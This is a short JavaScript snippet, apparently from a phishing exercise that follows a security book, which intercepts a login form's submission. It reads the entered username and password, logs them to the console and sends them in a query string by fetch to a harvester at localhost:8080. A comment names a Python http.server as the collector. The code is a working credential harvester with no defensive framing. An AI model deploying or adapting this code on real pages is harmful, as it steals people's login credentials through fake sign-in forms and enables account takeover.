document.getElementById("loginForm").addEventListener("submit", function (e) {
    e.preventDefault();
    const username = document.getElementById("username").value;
    const password = document.getElementById("password").value;
    const url = "http://localhost:8080"
    console.log("username:", username);
    console.log("password:", password);
    // logic for sending data to a external harvester, in this case the book recommends python http.server
    const queryParams = `username=${encodeURIComponent(username)}&password=${encodeURIComponent(password)}`
    fetch(`${url}?${queryParams}`)
});